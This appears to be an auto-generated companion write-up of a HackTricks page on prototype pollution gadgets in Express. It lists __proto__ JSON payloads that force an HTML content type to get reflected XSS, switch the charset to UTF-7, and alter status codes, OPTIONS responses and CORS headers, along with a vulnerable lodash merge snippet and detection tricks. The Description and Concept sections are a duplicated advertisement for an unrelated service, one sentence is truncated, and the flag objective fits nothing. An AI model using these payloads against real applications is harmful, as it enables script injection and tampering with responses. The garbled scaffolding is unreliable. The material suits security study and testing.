# Express Prototype Pollution Gadgets

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8EBA90A8624C48DD`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/deserialization/nodejs-proto-prototype-pollution/express-prototype-pollution-gadgets.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/deserialization/nodejs-proto-prototype-pollution/express-prototype-pollution-gadgets.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %}

## Concept

WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %}

## Objective

Reproduce the documented solution for Express Prototype Pollution Gadgets and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Change JSON content-type to HTML
- Render UTF7
- JSON spaces
- Exposed Headers

## Phases

### analysis: Change JSON content-type to HTML

In an Express app using a JSON content type response and reflecting a JSON: In these cases XSS isn't normally possible with a JSON content type. However, with prototype pollution we can confuse Express to serve up an HTML response. This vulnerability relies on the application using res.send(obj) and using the body parser with the application/json content type. By polluting body and _body properties, it's possible to cause Express to serve up the HTML content type and reflect the _body property,

```javascript
app.use(bodyParser.json({type: 'application/json'}));
app.post('/', function(req, res){
    _.merge({}, req.body);
   res.send(req.body);
});
```

**Expected:** {"__proto__":{"_body":true,"body":"evil()"}}

### analysis: Render UTF7

It's possible to make express render UTF-7 content with:

**Expected:** {"__proto__":{"content-type": "application/json; charset=utf-7"}}

### analysis: JSON spaces

The following PP will make attributes inside a JSON to have an extra space which won't break the functionality: Then a reflected JSON will looks like:

**Expected:** {"__proto__":{"json spaces": " "}}
...
{"foo":  "bar"} -- Note the extra space

### analysis: Exposed Headers

The following PP gadget will make the server send back the HTTP header: Access-Control-Expose_headers: foo It requires the CORS module to be installed

**Expected:** {"__proto__":{"exposedHeaders":["foo"]}}

### analysis: **OPTIONS Method**

With the following payload, it's possible to hide a method from an OPTIONS response:

**Expected:** // Original reponse: POST,GET,HEAD

// Payload:
{"__proto__":{"head":true}}

//New response: POST;GET

### analysis: **Status**

It's possible to change the returned status code using the following PP payload:

**Expected:** {"__proto__":{"status":510}}

### analysis: Error

When you assign to a prototype with a primitive such as a string, it produces a no-op operation since the prototype has to be an object. If you attempt to assign a prototype object to the Object.prototype itself, this will throw an exception. We can use these two behaviours to detect if prototype pollution was successful:

```javascript
({}).__proto__.__proto__={}//throws type exception
({}).__proto__.__proto__="x"//no-op does not throw exception
```

### analysis: Reflected Value

When an application includes an object in its response, creating an attribute with an unusual name alongside proto can be insightful. Specifically, if only the unusual attribute is returned in the response, this could indicate the application's vulnerability: Moreover, in scenarios where a library like Lodash is employed, setting a property both via prototype pollution (PP) and directly inside the object offers another diagnostic approach. If such a property is omitted from the response, it sugg

**Expected:** {"unusualName":"value","__proto__":"test"}
...
{"__proto__":{"a":"value1"},"a":"value2","b":"value3"}
// If 'b' is the only property reflected, this indicates prototype pollution in Lodash

### analysis: Allow Dots

There is an option in Express that allows you to create objects from query string parameters.\ You could definitely use it in a bug chain to exploit a prototype pollution vulnerability. ?foo.bar=baz create an object in Node.

**Expected:** {"__proto__":{"allowDots":true}}

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/deserialization/nodejs-proto-prototype-pollution/express-prototype-pollution-gadgets.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/deserialization/nodejs-proto-prototype-pollution/express-prototype-pollution-gadgets.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
